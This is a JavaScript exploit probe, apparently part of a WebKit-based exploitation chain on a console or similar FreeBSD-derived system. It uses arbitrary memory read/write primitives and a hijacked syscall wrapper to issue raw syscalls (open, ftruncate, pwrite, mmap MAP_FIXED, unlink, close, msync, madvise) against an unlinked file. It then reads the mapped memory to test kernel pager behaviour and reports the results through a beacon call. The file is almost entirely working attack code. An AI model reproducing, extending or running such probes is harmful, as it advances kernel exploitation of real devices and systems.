// probe269 — force a PFS pager re-read on an unlinked/closed inode.
// R0: open
// R1: ftruncate 0x2000 + fill 0x42
// R2: mmap(MAP_FIXED @0x30000000, 0x2000, RW, SHARED); unlink; close;
//     msync(MS_INVALIDATE); madvise(MADV_DONTNEED)
// finish: read_memory(0x30000000) -> the pager must re-read the file's blocks
//         from the unlinked inode.
const P269_PATH = '/user/system/webkit/webbrowser/p269_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);
const P269_MAP = 0x30000000;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P269_path = 0, P269_buf = 0;
let P269_fd = -1, P269_mmap = -2, P269_unlink = -2, P269_close = -2, P269_msync = -2, P269_madv = -2;

function P269_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P269_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P269_path = P269_str(P269_PATH);
  P269_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(P269_buf + i, 0x42);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P269_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const fdN = P269_prev(1);
    P269_fd = fdN === null ? -1 : Number(fdN);
    return [
      { rax: 480, address: t.syscall_wrapper, args: [P269_fd, 0x2000], tag: 'grow' },
      { rax: 476, address: t.syscall_wrapper, args: [P269_fd, P269_buf, 0x100, 0], tag: 'pw0' },
      { rax: 476, address: t.syscall_wrapper, args: [P269_fd, P269_buf, 0x100, 0x1000], tag: 'pw1' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fd = P269_fd;
  return [
    { rax: 477, address: t.syscall_wrapper, args: [P269_MAP, 0x2000, 3, 0x11, fd, 0], tag: 'mmap' }, // SHARED|FIXED
    { rax: 10, address: t.syscall_wrapper, args: [P269_path], tag: 'unlink' },
    { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { rax: 65, address: t.syscall_wrapper, args: [P269_MAP, 0x2000, 2], tag: 'msync' },  // MS_INVALIDATE
    { rax: 75, address: t.syscall_wrapper, args: [P269_MAP, 0x2000, 4], tag: 'madvise' }, // MADV_DONTNEED
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  P269_mmap = g(1); P269_unlink = g(2); P269_close = g(3); P269_msync = g(4); P269_madv = g(5);
  let hex = '', rerr = '';
  try {
    const bytes = read_memory(P269_MAP, 0x20, 'P269_MAP');
    for (let i = 0; i < 0x20; i++) hex += ('0' + bytes[i].toString(16)).slice(-2);
  } catch (e) { rerr = String((e && e.message) || e).slice(0, 40); }
  beacon('P269', `mmap=0x${P269_mmap.toString(16)}|unlink=${P269_unlink}|close=${P269_close}|msync=${P269_msync}|madv=${P269_madv}|map=${hex}|rerr=${rerr}`);
}
